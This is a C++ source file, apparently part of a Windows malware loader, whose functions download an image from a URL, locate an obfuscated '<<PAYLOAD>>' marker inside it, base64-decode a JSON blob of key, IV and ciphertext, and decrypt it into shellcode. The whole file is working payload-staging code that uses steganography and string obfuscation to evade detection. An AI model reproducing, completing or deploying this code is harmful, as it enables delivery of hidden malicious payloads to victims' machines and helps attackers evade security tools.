#include "Steganography.h"
#include <windows.h>
#include <stdio.h>
#include "crt/Mystring.h"
#include "Utils/obfuscate.h"
#include "network/network.h"
#include "crypto/crypto.h"
#include "Utils/json.h"

ImageInfo GetImage(const wchar_t* url) {
    ImageInfo image;
    if (!url || !*url) return image;

    bool https = false;
    usize pos = 0;

    if (url[4] == L's') {
        https = true;
        pos = 8;
    } else {
        pos = 7;
    }

    usize hostStart = pos;
    while (url[pos] && url[pos] != L':' && url[pos] != L'/') pos++;
    usize hostEnd = pos;

    INTERNET_PORT port = https ? 443 : 80;
    if (url[pos] == L':') {
        pos++;
        usize portStart = pos;
        while (url[pos] >= L'0' && url[pos] <= L'9') pos++;
        port = 0;
        for (usize i = portStart; i < pos; i++) {
            port = port * 10 + (url[i] - L'0');
        }
    }

    usize pathStart = pos;
    if (url[pathStart] != L'/') {
        pathStart = pos;
    }

    wchar_t hostBuf[256] = { 0 };
    for (usize i = 0; i < hostEnd - hostStart && i < 255; i++) {
        hostBuf[i] = url[hostStart + i];
    }

    wchar_t pathBuf[512] = { 0 };
    for (usize i = 0; i < 511 && url[pathStart + i]; i++) {
        pathBuf[i] = url[pathStart + i];
    }
    if (pathBuf[0] == 0) {
        pathBuf[0] = L'/';
        pathBuf[1] = 0;
    }

    MyString response = HttpGet(hostBuf, pathBuf, port, https);
    if (response.empty()) {
        return image;
    }

    for (usize i = 0; i < response.size(); ++i) {
        image.ImageBlob.push_back((BYTE)response[i]);
    }

    return image;
}

ImageInfo ExtractShellCode(const Vector<BYTE>& ImageBlob) {
    ImageInfo result;
    if (ImageBlob.empty()) {
        return result;
    }

    const char* marker = AY_OBFUSCATE("<<PAYLOAD>>");
    size_t markerLen = 11;
    size_t markerPos = 0;
    bool found = false;

    for (size_t i = 0; i < ImageBlob.size() - markerLen; ++i) {
        bool match = true;
        for (size_t j = 0; j < markerLen; ++j) {
            if (ImageBlob[i + j] != (BYTE)marker[j]) {
                match = false;
                break;
            }
        }
        if (match) {
            markerPos = i + markerLen;
            found = true;
            break;
        }
    }

    if (!found) {
        return result;
    }

    while (markerPos < ImageBlob.size()) {
        char c = (char)ImageBlob[markerPos];
        if (c == '\r' || c == '\n' || c == ' ' || c == '\t') {
            markerPos++;
        } else {
            break;
        }
    }

    MyString b64_data;
    for (size_t i = markerPos; i < ImageBlob.size(); ++i) {
        char c = (char)ImageBlob[i];
        if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') ||
            (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=') {
            char tmp[2] = { c, 0 };
            b64_data.append(tmp);
        } else {
            break;
        }
    }

    if (b64_data.empty()) {
        return result;
    }

    Vector<BYTE> json_bytes = base64_decode(b64_data);
    if (json_bytes.empty()) {
        return result;
    }

    MyString json_str((const char*)&json_bytes[0], json_bytes.size());

    Json j = Json::parse(json_str);

    MyString key_b64  = j.value(AY_OBFUSCATE("key"), "");
    MyString iv_b64   = j.value(AY_OBFUSCATE("iv"), "");
    MyString blob_b64 = j.value(AY_OBFUSCATE("blob"), "");

    if (key_b64.empty() || iv_b64.empty() || blob_b64.empty()) {
        return result;
    }

    result.shellcode = decryptShellCode(key_b64, iv_b64, blob_b64);

    return result;
}
